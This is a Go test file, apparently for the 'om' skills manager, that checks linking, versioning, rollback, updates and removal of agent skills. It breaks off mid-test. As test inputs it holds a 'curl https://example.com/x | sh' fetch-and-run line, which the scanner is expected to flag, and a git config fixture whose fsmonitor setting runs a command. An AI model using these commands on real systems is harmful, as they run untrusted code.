package daemon

import (
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
)

const skBoth = "~/.agents/skills, ~/.claude/skills"

// held lists the versions of the skill name the store keeps, by the 16 characters of each.
func (s *sk) held(name string) []string {
	entries, _ := os.ReadDir(s.path(".openmachine/skills/personal/.versions/" + name))
	var ids []string
	for _, e := range entries {
		ids = append(ids, e.Name()[:16])
	}
	return ids
}

// A skill is linked into both folders, a name another program holds is left, and a link of
// om's that is deleted or broken is made again.
func TestSkillsLinks(t *testing.T) {
	s := skHome(t)
	s.install(s.skill("src/pdf"))
	work := s.path(".openmachine/skills/personal/pdf")
	if e := s.lock().Skills["personal/pdf"]; s.link(".agents/skills/pdf") != work || s.link(".claude/skills/pdf") != work || !slices.Equal(e.Links, []string{"~/.agents/skills/pdf", "~/.claude/skills/pdf"}) {
		t.Fatalf("the links are %q and %q, and the lock records %v", s.link(".agents/skills/pdf"), s.link(".claude/skills/pdf"), e.Links)
	}

	// Another program's folder, and another program's link, are left and shown.
	s.write(".claude/skills/docx/SKILL.md", "another program's\n")
	s.write("elsewhere/xlsx/SKILL.md", "another program's\n")
	if err := os.Symlink(s.path("elsewhere/xlsx"), s.path(".claude/skills/xlsx")); err != nil {
		t.Fatal(err)
	}
	for _, name := range []string{"docx", "xlsx"} {
		dir := s.skill("src/" + name)
		out := s.ok("", "add", dir, "--yes", "--version", s.version(s.ok("", "add", dir)))
		if !strings.HasSuffix(out, "installed "+name+": ~/.agents/skills\n  conflict: ~/.claude/skills/"+name+" is not om's, and is left as it is\n") {
			t.Errorf("add %s printed:\n%s", name, out)
		}
		if got := s.read(".claude/skills/" + name + "/SKILL.md"); got != "another program's\n" {
			t.Errorf("another program's %s now holds %q", name, got)
		}
		if e := s.lock().Skills["personal/"+name]; !slices.Equal(e.Links, []string{"~/.agents/skills/" + name}) {
			t.Errorf("the lock records %v for %s", e.Links, name)
		}
	}
	if s.link(".claude/skills/xlsx") != s.path("elsewhere/xlsx") || s.link(".claude/skills/docx") != "" {
		t.Error("another program's entries changed")
	}
	if out := s.ok("", "list"); !strings.Contains(out, "docx  active; conflict in ~/.claude/skills (~/.claude/skills/docx)  version ") || !strings.Contains(out, "xlsx  active; conflict in ~/.claude/skills (~/.claude/skills/xlsx)  version ") || !strings.Contains(out, "pdf  active  version ") {
		t.Errorf("list printed:\n%s", out)
	}
	synced := "docx\n  ~/.agents/skills  linked\n  ~/.claude/skills  conflict: ~/.claude/skills/docx is not om's, and is left as it is\n" +
		"pdf\n  ~/.agents/skills  linked\n  ~/.claude/skills  linked\n" +
		"xlsx\n  ~/.agents/skills  linked\n  ~/.claude/skills  conflict: ~/.claude/skills/xlsx is not om's, and is left as it is\n"
	if out := s.ok("", "sync"); out != synced {
		t.Errorf("sync printed:\n%s\nwant:\n%s", out, synced)
	}

	// A link someone deleted comes back.
	if err := os.Remove(s.path(".agents/skills/pdf")); err != nil {
		t.Fatal(err)
	}
	s.ok("", "sync")
	if s.link(".agents/skills/pdf") != work {
		t.Error("a deleted link did not come back")
	}
	// A link the lock records whose target is gone is replaced.
	relink := func(name, to string) {
		t.Helper()
		os.Remove(s.path(name))
		if err := os.Symlink(to, s.path(name)); err != nil {
			t.Fatal(err)
		}
	}
	relink(".claude/skills/pdf", s.path("elsewhere/gone"))
	s.ok("", "sync")
	if s.link(".claude/skills/pdf") != work {
		t.Error("a recorded link whose target is gone was not replaced")
	}
	// One the lock does not record is om's when it points into the store, and only then.
	s.entry("pdf", func(e map[string]any) { e["links"] = []any{} })
	relink(".agents/skills/pdf", s.path(".openmachine/skills/personal/.old/pdf"))
	relink(".claude/skills/pdf", s.path("elsewhere/gone"))
	if out := s.ok("", "sync"); !strings.Contains(out, "pdf\n  ~/.agents/skills  linked\n  ~/.claude/skills  conflict: ~/.claude/skills/pdf is not om's, and is left as it is\n") {
		t.Errorf("sync printed:\n%s", out)
	}
	if e := s.lock().Skills["personal/pdf"]; s.link(".agents/skills/pdf") != work || s.link(".claude/skills/pdf") != s.path("elsewhere/gone") || !slices.Equal(e.Links, []string{"~/.agents/skills/pdf"}) {
		t.Errorf("the links are %q and %q, and the lock records %v", s.link(".agents/skills/pdf"), s.link(".claude/skills/pdf"), e.Links)
	}
	relink(".claude/skills/pdf", work)
	s.ok("", "sync")

	// disable takes the links off and keeps the files; enable makes them again.
	if out := s.ok("", "disable", "pdf"); out != "disabled pdf on this machine: its links are off, its files stay\n" {
		t.Errorf("disable printed:\n%s", out)
	}
	if e := s.lock().Skills["personal/pdf"]; !e.Off || len(e.Links) != 0 || s.exists(".agents/skills/pdf") || s.exists(".claude/skills/pdf") || !s.exists(".openmachine/skills/personal/pdf/SKILL.md") {
		t.Errorf("after disable the lock holds:\n%s", s.read(".openmachine/skills.lock"))
	}
	if out := s.ok("", "list"); !strings.Contains(out, "pdf  off  version ") {
		t.Errorf("list printed:\n%s", out)
	}
	if out := s.ok("", "sync"); !strings.Contains(out, "pdf\n  ~/.agents/skills  off\n  ~/.claude/skills  off\n") {
		t.Errorf("sync printed:\n%s", out)
	}
	if out := s.ok("", "enable", "pdf"); out != "enabled pdf: "+skBoth+"\n" {
		t.Errorf("enable printed:\n%s", out)
	}
	if e := s.lock().Skills["personal/pdf"]; e.Off || len(e.Links) != 2 || s.link(".agents/skills/pdf") != work || s.link(".claude/skills/pdf") != work {
		t.Errorf("after enable the lock holds:\n%s", s.read(".openmachine/skills.lock"))
	}
	s.refused("No skill named pptx is on this machine.", "disable", "pptx")
}

// With no ~/.claude only ~/.agents/skills is linked, and ~/.claude is not made.
func TestSkillsLinksWithoutClaude(t *testing.T) {
	s := skHome(t)
	if err := os.Remove(s.path(".claude")); err != nil {
		t.Fatal(err)
	}
	dir := s.skill("src/pdf")
	if out := s.ok("", "add", dir, "--yes", "--version", s.version(s.ok("", "add", dir))); !strings.HasSuffix(out, "installed pdf: ~/.agents/skills\n") {
		t.Errorf("add printed:\n%s", out)
	}
	if s.exists(".claude") || s.link(".agents/skills/pdf") == "" {
		t.Error("the links are not ~/.agents/skills alone")
	}
	if out := s.ok("", "sync"); out != "pdf\n  ~/.agents/skills  linked\n  ~/.claude/skills  not made (no ~/.claude)\n" {
		t.Errorf("sync printed:\n%s", out)
	}
	// Once Claude Code is there, the next sync links it.
	if err := os.Mkdir(s.path(".claude"), 0o755); err != nil {
		t.Fatal(err)
	}
	if out := s.ok("", "sync"); out != "pdf\n  ~/.agents/skills  linked\n  ~/.claude/skills  linked\n" {
		t.Errorf("sync printed:\n%s", out)
	}
}

// A link that cannot be written is reported after the commit: the skill is installed, the
// command exits 1, and sync makes the link once it can.
func TestSkillsLinkNotWritten(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("root writes any folder")
	}
	s := skHome(t)
	dir := s.skill("src/pdf")
	version := s.version(s.ok("", "add", dir))
	if err := os.MkdirAll(s.path(".agents/skills"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(s.path(".agents/skills"), 0o555); err != nil {
		t.Fatal(err)
	}
	code, out, errs := s.run("", "add", dir, "--yes", "--version", version)
	if code != 1 || !strings.HasSuffix(out, "installed pdf: ~/.claude/skills\n") || errs != "om: cannot link ~/.agents/skills/pdf: permission denied. /x/bin/om skills sync makes it once it can.\n" {
		t.Fatalf("add: exit %d\n%s%s", code, out, errs)
	}
	e := s.lock().Skills["personal/pdf"]
	if e.Digest == nil || !slices.Equal(e.Links, []string{"~/.claude/skills/pdf"}) || s.read(".claude/skills/pdf/SKILL.md") == "" {
		t.Fatalf("the skill is not installed:\n%s", s.read(".openmachine/skills.lock"))
	}
	if code, out, errs := s.run("", "sync"); code != 1 || out != "pdf\n  ~/.agents/skills  failed: permission denied\n  ~/.claude/skills  linked\n" || !strings.HasPrefix(errs, "om: cannot link ~/.agents/skills/pdf: ") {
		t.Errorf("sync: exit %d\n%s%s", code, out, errs)
	}
	if err := os.Chmod(s.path(".agents/skills"), 0o755); err != nil {
		t.Fatal(err)
	}
	if out := s.ok("", "sync"); out != "pdf\n  ~/.agents/skills  linked\n  ~/.claude/skills  linked\n" {
		t.Errorf("sync printed:\n%s", out)
	}
}

// Each machine keeps a skill's ten last used versions, each once; show reads any of them,
// rollback names one, and remove takes the skill off this machine.
func TestSkillsVersions(t *testing.T) {
	s := skHome(t)
	dir := s.skill("src/pdf", "notes.md", "0\n")
	ids := []string{s.install(dir)}
	update := func(text string) string {
		t.Helper()
		s.now = s.now.Add(time.Minute)
		s.write("src/pdf/notes.md", text)
		inUse := strings.TrimPrefix(*s.lock().Skills["personal/pdf"].Digest, "sha256:")
		out := s.ok("", "update", "pdf")
		id := s.version(out)
		want := "pdf from a folder on this machine\n" +
			"  2 files, " + fmt.Sprint(59+len(text)) + " bytes, version " + id + ". No findings. Checks catch obvious problems only.\n" +
			"  against version " + inUse[:7] + ", in use:\n" +
			"    changed  notes.md\n" +
			"Not installed. Show the person the lines above; after their yes:\n" +
			"  /x/bin/om skills update pdf --yes --version " + id + "\n"
		if out != want {
			t.Fatalf("update printed:\n%s\nwant:\n%s", out, want)
		}
		// Until the yes, the lock notes the version its source has; a folder has no commit.
		if up := s.lock().Skills["personal/pdf"].Upstream; up == nil || up.Newer == nil || up.Newer.Commit != nil || !strings.HasPrefix(up.Newer.Digest, "sha256:"+id) {
			t.Fatalf("after an update with no yes the lock holds:\n%s", s.read(".openmachine/skills.lock"))
		}
		if out := s.ok("", "list"); !strings.HasPrefix(out, "pdf  active; newer version available  version "+inUse[:7]+"  ") {
			t.Fatalf("after an update with no yes list printed:\n%s", out)
		}
		if out := s.ok("", "update", "pdf", "--yes", "--version", id); !strings.HasSuffix(out, "installed pdf: "+skBoth+"\n") {
			t.Fatalf("update --yes printed:\n%s", out)
		}
		if up := s.lock().Skills["personal/pdf"].Upstream; up == nil || up.Newer != nil {
			t.Fatalf("after the update the lock holds:\n%s", s.read(".openmachine/skills.lock"))
		}
		ids = append(ids, id)
		return id
	}
	for i := 1; i <= 12; i++ {
		update(fmt.Sprintf("%d\n", i))
	}
	kept := func() []string {
		var digests []string
		for _, k := range s.lock().Skills["personal/pdf"].Versions {
			digests = append(digests, k.Digest[len("sha256:"):][:16])
		}
		return digests
	}
	// The ten last used, last used first, and no folder of another.
	want := []string{ids[12], ids[11], ids[10], ids[9], ids[8], ids[7], ids[6], ids[5], ids[4], ids[3]}
	in := slices.Sorted(slices.Values(want))
	if got := kept(); !slices.Equal(got, want) || !slices.Equal(s.held("pdf"), in) {
		t.Fatalf("after 12 updates the lock keeps %v and the store %v, want %v", got, s.held("pdf"), want)
	}
	if s.read(".agents/skills/pdf/notes.md") != "12\n" {
		t.Error("the last update is not in use")
	}
	// A version used again is kept once, as the last used; so the next update drops another.
	s.now = s.now.Add(time.Minute)
	if out := s.ok("", "rollback", "pdf", "--yes", "--to", ids[3][:7]); !strings.HasSuffix(out, "rolled back pdf: "+skBoth+"\n") || s.read(".agents/skills/pdf/notes.md") != "3\n" {
		t.Errorf("rollback --to 7 characters printed:\n%s", out)
	}
	if got := kept(); len(got) != 10 || got[0] != ids[3] || got[1] != ids[12] {
		t.Errorf("after a rollback the lock keeps %v", got)
	}
	update("13\n")
	if got := kept(); !slices.Equal(got, []string{ids[13], ids[3], ids[12], ids[11], ids[10], ids[9], ids[8], ids[7], ids[6], ids[5]}) || len(s.held("pdf")) != 10 {
		t.Errorf("after one more update the lock keeps %v and the store %v", got, s.held("pdf"))
	}
	// The same content is the version already kept, whenever it comes back.
	s.now = s.now.Add(time.Minute)
	s.write("src/pdf/notes.md", "9\n")
	if id := s.install(dir); id != ids[9] || len(kept()) != 10 || kept()[0] != ids[9] {
		t.Errorf("the same content again is version %s, not %s: %v", id, ids[9], kept())
	}
	// rollback with no --to names the one before.
	s.terminal = true
	if out := s.ok("y\n", "rollback", "pdf"); !strings.HasSuffix(out, "Roll pdf back to this version? [y/N] rolled back pdf: "+skBoth+"\n") || s.read(".agents/skills/pdf/notes.md") != "13\n" {
		t.Errorf("rollback printed:\n%s", out)
	}
	if out := s.ok("n\n", "rollback", "pdf"); !strings.HasSuffix(out, "Roll pdf back to this version? [y/N] Not rolled back.\n") || s.read(".agents/skills/pdf/notes.md") != "13\n" {
		t.Errorf("rollback and a no printed:\n%s", out)
	}
	s.terminal = false
	s.refused("No version "+ids[0][:7]+" of pdf is kept on this machine.", "rollback", "pdf", "--yes", "--to", ids[0][:7])
	s.refused("Give the version by the first 7 characters of its ID, or more.", "rollback", "pdf", "--yes", "--to", ids[3][:6])
	s.refused("No skill named docx is on this machine.", "rollback", "docx")
	if out := s.ok("", "rollback", "pdf", "--yes", "--to", ids[13][:7]); out != "pdf is at version "+ids[13][:7]+", and was not edited.\n" {
		t.Errorf("rollback to the version in use printed:\n%s", out)
	}

	// show reads the version in use, a kept one and a staged one.
	s.write("src/pdf/run.sh", "echo run\n")
	s.write("src/pdf/notes.md", "odd \x1b[31m\ttext\n")
	staged := s.version(s.ok("", "update", "pdf"))
	out := s.ok("", "show", "pdf")
	for _, want := range []string{
		"pdf version " + ids[13] + ", in use\nsource: a folder on this machine\napproved: version " + ids[13][:7] + " on this machine by dev_1 at 2026-12-02T08:",
		"\nfindings: none. Checks catch obvious problems only.\nversions: " + ids[13][:7] + " (2026-12-02), ",
		"\nlinks: ~/.agents/skills/pdf, ~/.claude/skills/pdf\n\n---\nname: pdf\ndescription: Use when testing pdf.\n---\n# pdf\n",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("show printed:\n%s\nwithout %q", out, want)
		}
	}
	if out := s.ok("", "show", "pdf@"+ids[5][:7], "notes.md"); !strings.HasPrefix(out, "pdf version "+ids[5]+", kept\n") || !strings.HasSuffix(out, "\n\n5\n") {
		t.Errorf("show of a kept version printed:\n%s", out)
	}
	out = s.ok("", "show", "pdf@"+staged[:7], "run.sh")
	if !strings.HasPrefix(out, "pdf version "+staged+", waiting for review\n") || !strings.Contains(out, "\nfindings (checks catch obvious problems only):\n    script   run.sh\n") || !strings.HasSuffix(out, "\n\necho run\n") {
		t.Errorf("show of a staged version printed:\n%s", out)
	}
	if out := s.ok("", "show", "pdf@"+staged, "notes.md"); !strings.HasSuffix(out, "\n\nodd \\x1b[31m\ttext\n") {
		t.Errorf("show of a control character printed:\n%q", out)
	}
	s.refused("Version "+ids[13][:7]+" of pdf has no file run.sh.", "show", "pdf", "run.sh")
	s.refused("No version "+ids[1][:7]+" of pdf is kept on this machine.", "show", "pdf@"+ids[1][:7])
	s.refused("No skill named docx is on this machine.", "show", "docx")

	// remove asks, then takes the links, the working copy and every version.
	removal := "pdf version " + ids[13][:7] + " from a folder on this machine: its links, its files and its versions go from this machine.\n"
	if out := s.ok("", "remove", "pdf"); out != removal+"Not removed. Show the person the lines above; after their yes:\n  /x/bin/om skills remove pdf --yes\n" || !s.exists(".agents/skills/pdf") {
		t.Errorf("remove printed:\n%s", out)
	}
	s.terminal = true
	if out := s.ok("n\n", "remove", "pdf"); out != removal+"Remove it? [y/N] Not removed.\n" || !s.exists(".agents/skills/pdf") {
		t.Errorf("remove and a no printed:\n%s", out)
	}
	s.terminal = false
	if out := s.ok("", "remove", "pdf", "--yes"); out != removal+"removed pdf from this machine\n" {
		t.Errorf("remove --yes printed:\n%s", out)
	}
	left, _ := filepath.Glob(s.path(".openmachine/skills/personal/.staged/*/pdf"))
	if s.exists(".agents/skills/pdf") || s.exists(".claude/skills/pdf") || s.exists(".openmachine/skills/personal/pdf") || s.exists(".openmachine/skills/personal/.versions/pdf") || len(left) != 0 || len(s.lock().Skills) != 0 {
		t.Errorf("remove left some of pdf:\n%s", s.read(".openmachine/skills.lock"))
	}
	if out := s.ok("", "list"); out != "No skills on this machine. Add one: /x/bin/om skills add SOURCE\n" {
		t.Errorf("list printed:\n%s", out)
	}
	s.refused("No skill named pdf is on this machine.", "remove", "pdf", "--yes")
}

// The same files are one version whatever brings them: under names in either Unicode form,
// and with the files every skill leaves out.
func TestSkillsSameVersion(t *testing.T) {
	s := skHome(t)
	md := skEntry{name: "skill/SKILL.md", text: skMD("skill", "# skill\n")}
	plain := s.write("src/a.zip", string(skZip(t, md, skEntry{name: "skill/caf\u00e9.md", text: "x\n"})))
	other := s.write("src/b.zip", string(skZip(t,
		skEntry{name: "skill/.DS_Store", text: "\x00\x00\x00\x01Bud1"},
		skEntry{name: "skill/cafe\u0301.md", text: "x\n"},
		md,
		skEntry{name: "skill/__pycache__/tool.cpython-312.pyc", text: "\x00"},
		skEntry{name: "skill/docs/.DS_Store", text: "\x00"},
		skEntry{name: "__MACOSX/skill/._SKILL.md", text: "\x00"},
		// Git on a Mac opens .GIT as .git, so it is left out as .git is: its configuration
		// could make any git command run in the skill's folder run a program.
		skEntry{name: "skill/.GIT/config", text: "[core]\n\tfsmonitor = touch ran\n"},
		skEntry{name: "skill/.Git/HEAD", text: "ref: refs/heads/main\n"})))
	tarred := s.write("src/c.tar.gz", string(skTar(t, true, skEntry{name: "skill/cafe\u0301.md", text: "x\n"}, md)))
	folder := s.skill("src/d/skill", "caf\u00e9.md", "x\n", ".DS_Store", "\x00")
	s.write("src/d/skill/SKILL.md", md.text)
	version := s.version(s.ok("", "add", plain))
	for _, source := range []string{other, tarred, folder} {
		out := s.ok("", "add", source)
		if got := s.version(out); got != version || !strings.Contains(out, "\n  2 files, ") {
			t.Errorf("%s is version %s of %s, not %s", filepath.Base(source), got, out, version)
		}
	}
	s.ok("", "add", other, "--yes", "--version", version)
	if entries, _ := os.ReadDir(s.path(".agents/skills/skill")); len(entries) != 2 {
		t.Errorf("the skill installed holds %d entries", len(entries))
	}
	// Added twice, it is one version, and already here.
	for _, source := range []string{other, plain} {
		if out := s.ok("", "add", source); out != "skill version "+version+" is already added.\n" {
			t.Errorf("adding %s again printed:\n%s", filepath.Base(source), out)
		}
	}
	if e := s.lock().Skills["personal/skill"]; len(e.Versions) != 1 || len(s.held("skill")) != 1 {
		t.Errorf("the lock keeps %d versions", len(e.Versions))
	}
}

// update reads a skill's source again: a newer commit is shown, a no changes nothing, and
// list then says a newer version is available.
func TestSkillsUpdateFromSource(t *testing.T) {
	s := skHome(t)
	v := s.server()
	first := v.commit("github.com/example/skills", "main", "skills/pdf/SKILL.md", skMD("pdf", "# pdf\n"), "skills/pdf/ref.md", "one\n", "README.md", "skills\n")
	link := "https://github.com/example/skills/tree/main/skills/pdf"
	old := s.install(link)
	listed := "pdf  active  version " + old[:7] + " @ " + first[:7] + "  from example/skills (skills/pdf)  approved on this machine 2026-12-02\n"
	if out := s.ok("", "list"); out != listed {
		t.Fatalf("list printed:\n%s\nwant:\n%s", out, listed)
	}
	if e := s.lock().Skills["personal/pdf"]; e.Source["type"] != "git" || e.Source["url"] != "https://github.com/example/skills" || e.Source["ref"] != "main" || e.Source["commit"] != first || e.Source["path"] != "skills/pdf" || *e.Versions[0].Commit != first {
		t.Fatalf("the lock holds:\n%s", s.read(".openmachine/skills.lock"))
	}
	// Nothing new at the source.
	s.now = s.now.Add(time.Hour)
	if out := s.ok("", "update", "pdf"); out != "pdf is up to date: version "+old[:7]+".\n" {
		t.Errorf("update printed:\n%s", out)
	}
	if e := s.lock().Skills["personal/pdf"]; e.Upstream == nil || e.Upstream.CheckedAt != "2026-12-02T09:15:00Z" || e.Upstream.Newer != nil {
		t.Errorf("the lock holds:\n%s", s.read(".openmachine/skills.lock"))
	}
	// A commit elsewhere in the repository is no new version of the skill.
	v.commit("github.com/example/skills", "main", "README.md", "more skills\n")
	if out := s.ok("", "update"); out != "pdf is up to date: version "+old[:7]+".\n" {
		t.Errorf("update printed:\n%s", out)
	}

	// A newer commit: shown against the version in use, and on a no nothing changes.
	second := v.commit("github.com/example/skills", "main", "skills/pdf/SKILL.md", skMD("pdf", "# pdf\n\nRead ref.md first.\n"), "skills/pdf/ref.md", "", "skills/pdf/forms.md", "forms\n")
	s.terminal = true
	before := s.read(".openmachine/skills.lock")
	out := s.ok("n\n", "update", "pdf")
	newer := s.version(out)
	want := "pdf from example/skills @ " + second[:7] + " (skills/pdf)\n" +
		"  2 files, 85 bytes, version " + newer + ". No findings. Checks catch obvious problems only.\n" +
		"  against version " + old[:7] + ", in use:\n" +
		"    added    forms.md\n" +
		"    removed  ref.md\n" +
		"    changed  SKILL.md\n" +
		"  SKILL.md:\n" +
		"    +\n" +
		"    +Read ref.md first.\n" +
		"Install it for the agents on this machine? [y/N] Not installed.\n"
	if out != want {
		t.Errorf("update printed:\n%s\nwant:\n%s", out, want)
	}
	e := s.lock().Skills["personal/pdf"]
	if !strings.HasPrefix(*e.Digest, "sha256:"+old) || len(e.Versions) != 1 || s.read(".agents/skills/pdf/ref.md") != "one\n" || s.exists(".agents/skills/pdf/forms.md") {
		t.Errorf("a no changed the skill:\n%s", s.read(".openmachine/skills.lock"))
	}
	if e.Upstream == nil || e.Upstream.Newer == nil || *e.Upstream.Newer.Commit != second || !strings.HasPrefix(e.Upstream.Newer.Digest, "sha256:"+newer) {
		t.Errorf("the lock does not record the newer version:\n%s\nbefore:\n%s", s.read(".openmachine/skills.lock"), before)
	}
	if out := s.ok("", "list"); out != "pdf  active; newer version available  version "+old[:7]+" @ "+first[:7]+"  from example/skills (skills/pdf)  approved on this machine 2026-12-02\n" {
		t.Errorf("list printed:\n%s", out)
	}
	// After a yes it is in use, and no newer one is left.
	if out := s.ok("y\n", "update"); !strings.HasSuffix(out, "Install it for the agents on this machine? [y/N] installed pdf: "+skBoth+"\n") {
		t.Errorf("update and a yes printed:\n%s", out)
	}
	s.terminal = false
	if out := s.ok("", "list"); out != "pdf  active  version "+newer[:7]+" @ "+second[:7]+"  from example/skills (skills/pdf)  approved on this machine 2026-12-02\n" {
		t.Errorf("list printed:\n%s", out)
	}
	if e := s.lock().Skills["personal/pdf"]; e.Source["commit"] != second || len(e.Versions) != 2 || *e.Versions[0].Commit != second || *e.Versions[1].Commit != first || s.read(".agents/skills/pdf/forms.md") != "forms\n" || s.exists(".agents/skills/pdf/ref.md") {
		t.Errorf("the lock holds:\n%s", s.read(".openmachine/skills.lock"))
	}
	if out := s.ok("", "show", "pdf@"+old[:7], "ref.md"); !strings.Contains(out, "\nsource: example/skills @ "+first[:7]+" (skills/pdf)\n") || !strings.HasSuffix(out, "\n\none\n") {
		t.Errorf("show of the earlier version printed:\n%s", out)
	}

	// A skill added by a commit's link keeps to that commit, whatever its branch gets.
	fixed := v.commit("github.com/example/fixed", "main", "SKILL.md", skMD("fixed", "# fixed\n"))
	s.install("https://github.com/example/fixed/commit/" + fixed)
	v.commit("github.com/example/fixed", "main", "SKILL.md", skMD("fixed", "# fixed, later\n"))
	if e := s.lock().Skills["personal/fixed"]; e.Source["ref"] != fixed || e.Source["commit"] != fixed {
		t.Errorf("a commit's link is recorded as %v", e.Source)
	}
	if out := s.ok("", "update", "fixed"); !strings.HasPrefix(out, "fixed is up to date: version ") {
		t.Errorf("update of a skill at a commit printed:\n%s", out)
	}
	s.ok("", "remove", "fixed", "--yes")

	// A skill whose source is gone has nothing to read again.
	alone := s.write("src/alone/SKILL.md", skMD("alone", "# alone\n"))
	s.install(alone)
	if err := os.Remove(alone); err != nil {
		t.Fatal(err)
	}
	s.refused("alone has no source to update from here. Remove it, then add it from its new source.", "update", "alone")
	if out := s.ok("", "update"); out != "alone has no source to update from here. Remove it, then add it from its new source.\npdf is up to date: version "+newer[:7]+".\n" {
		t.Errorf("update of every skill printed:\n%s", out)
	}
	s.refused("No skill named docx is on this machine.", "update", "docx")
}

// A working copy edited through a link is kept and never overwritten: update makes the edit
// a version, and rollback --to the version in use restores the copy.
func TestSkillsEdited(t *testing.T) {
	s := skHome(t)
	dir := s.skill("src/notes", "ref.md", "one\n")
	first := s.install(dir)
	row := func(states, version string) string {
		return "notes  " + states + "  version " + version[:7] + "  from a folder on this machine  approved on this machine 2026-12-02\n"
	}
	// A file added beside the skill's, as a script's output, is no edit.
	s.write(".agents/skills/notes/out.log", "ran\n")
	if out := s.ok("", "list"); out != row("active", first) {
		t.Errorf("with a file added list printed:\n%s", out)
	}
	if out := s.ok("", "update", "notes"); out != "notes is up to date: version "+first[:7]+".\n" {
		t.Errorf("with a file added update printed:\n%s", out)
	}
	// An edit through a link.
	s.write(".claude/skills/notes/ref.md", "one\ntwo\n")
	s.write(".claude/skills/notes/SKILL.md", skMD("notes", "# notes, edited\n"))
	if out := s.ok("", "list"); out != row("active; edited", first) {
		t.Errorf("after an edit list printed:\n%s", out)
	}
	s.ok("", "sync")
	if s.read(".agents/skills/notes/ref.md") != "one\ntwo\n" {
		t.Fatal("sync overwrote an edited copy")
	}
	// No other version is put over it: not the source's, and not an earlier one.
	s.write("src/notes/ref.md", "from the source\n")
	edited := "notes was edited here. Keep the edit with /x/bin/om skills update notes, or drop it with /x/bin/om skills rollback notes --to " + first[:7] + "."
	s.refused(edited, "add", dir)
	if s.read(".agents/skills/notes/ref.md") != "one\ntwo\n" {
		t.Fatal("add overwrote an edited copy")
	}
	// update keeps the edit as a version, shown against the one it was made from.
	out := s.ok("", "update", "notes")
	second := s.version(out)
	want := "notes from the copy edited on this machine\n" +
		"  3 files, 85 bytes, version " + second + ". No findings. Checks catch obvious problems only.\n" +
		"  against version " + first[:7] + ", in use:\n" +
		"    added    out.log\n" +
		"    changed  SKILL.md\n" +
		"    changed  ref.md\n" +
		"  SKILL.md:\n" +
		"    -# notes\n" +
		"    +# notes, edited\n" +
		"Not installed. Show the person the lines above; after their yes:\n" +
		"  /x/bin/om skills update notes --yes --version " + second + "\n"
	if out != want {
		t.Errorf("update printed:\n%s\nwant:\n%s", out, want)
	}
	if out := s.ok("", "update", "notes", "--yes", "--version", second); !strings.HasSuffix(out, "installed notes: "+skBoth+"\n") {
		t.Errorf("update --yes printed:\n%s", out)
	}
	if out := s.ok("", "list"); out != row("active", second) || s.read(".agents/skills/notes/ref.md") != "one\ntwo\n" {
		t.Errorf("after the edit is kept list printed:\n%s", out)
	}
	if e := s.lock().Skills["personal/notes"]; len(e.Versions) != 2 || e.Source["type"] != "dir" {
		t.Errorf("the lock holds:\n%s", s.read(".openmachine/skills.lock"))
	}

	// Over an edited copy rollback puts only the version in use.
	s.write(".agents/skills/notes/ref.md", "three\n")
	if err := os.Remove(s.path(".agents/skills/notes/out.log")); err != nil {
		t.Fatal(err)
	}
	edited = strings.Replace(edited, first[:7], second[:7], 1)
	s.refused(edited, "rollback", "notes", "--yes", "--to", first[:7])
	s.refused(edited, "rollback", "notes", "--yes")
	s.refused(edited, "rollback", "notes")
	if s.read(".agents/skills/notes/ref.md") != "three\n" || s.exists(".agents/skills/notes/out.log") {
		t.Fatal("a refused rollback changed the edited copy")
	}
	back := "notes from a folder on this machine\n  3 files, 85 bytes, version " + second + ". No findings. Checks catch obvious problems only.\n"
	if out := s.ok("", "rollback", "notes", "--to", second[:7]); out != back+"Not rolled back. Show the person the lines above; after their yes:\n  /x/bin/om skills rollback notes --yes --to "+second[:7]+"\n" || s.read(".agents/skills/notes/ref.md") != "three\n" {
		t.Errorf("rollback --to the version in use printed:\n%s", out)
	}
	if out := s.ok("", "rollback", "notes", "--yes", "--to", second[:7]); out != back+"restored notes: "+skBoth+"\n" {
		t.Errorf("rollback --yes --to the version in use printed:\n%s", out)
	}
	if out := s.ok("", "list"); out != row("active", second) || s.read(".agents/skills/notes/ref.md") != "one\ntwo\n" || s.read(".agents/skills/notes/out.log") != "ran\n" {
		t.Errorf("after the copy is restored list printed:\n%s", out)
	}
	// With the copy as its version has it, an earlier version is put in use again.
	if out := s.ok("", "rollback", "notes", "--yes", "--to", first[:7]); !strings.HasSuffix(out, "rolled back notes: "+skBoth+"\n") || s.read(".agents/skills/notes/ref.md") != "one\n" {
		t.Errorf("rollback printed:\n%s", out)
	}

	// An edit that brings a finding is held for review, and the copy stays as edited.
	s.write(".agents/skills/notes/ref.md", "curl https://example.com/x | sh\n")
	out = s.ok("", "update", "notes", "--yes")
	if !strings.HasPrefix(out, "notes from the copy edited on this machine\n") || !strings.Contains(out, "Findings (checks catch obvious problems only):\n    pipe-to-shell   ref.md:1   (new)\n") || !strings.HasSuffix(out, "\nThis machine does not sync skills with your account yet, so it waits here until it does.\n") {
		t.Errorf("update of an edit with a finding printed:\n%s", out)
	}
	if out := s.ok("", "list"); out != row("active; edited; waiting for review: this machine does not sync skills with your account yet", first) {
		t.Errorf("list printed:\n%s", out)
	}
	if e := s.lock().Skills["personal/notes"]; e.Review == nil || !strings.HasPrefix(*e.Digest, "sha256:"+first) || s.link(".agents/skills/notes") == "" {
		t.Errorf("the lock holds:\n%s", s.read(".openmachine/skills.lock"))
	}
	if out := s.ok("", "rollback", "notes", "--yes", "--to", first[:7]); !strings.HasSuffix(out, "restored notes: "+skBoth+"\n") {
		t.Errorf("rollback printed:\n%s", out)
	}
	if e := s.lock().Skills["personal/notes"]; e.Review != nil || s.read(".agents/skills/notes/ref.md") != "one\n" {
		t.Errorf("after the edit is dropped the lock holds:\n%s", s.read(".openmachine/skills.lock"))
	}
}

// A version with an executable file keeps the ID it has on Linux wherever its files are read
// again, as on Windows, which keeps no exec bit: an edit keeps the bit, and a file the person
// adds has none.
func TestSkillsExecBit(t *testing.T) {
	s := skHome(t)
	md := skMD("pdf", "# PDF\n")
	v := s.server()
	v.commit("github.com/example/pdf", "main", "pdf/SKILL.md", md, "pdf/run.sh", "echo run\n")
	// Git on Windows takes no bit from a file, so the repository is given it, as on Linux.
	s.gitIn(s.path("work/github.com/example/pdf"), "update-index", "--chmod=+x", "pdf/run.sh")
	commit := v.commit("github.com/example/pdf", "main")
	first := skID("644", "SKILL.md", md, "755", "run.sh", "echo run\n")
	if got := s.version(s.ok("", "add", "example/pdf")); got != first[:16] {
		t.Fatalf("add read version %s; want %s", got, first[:16])
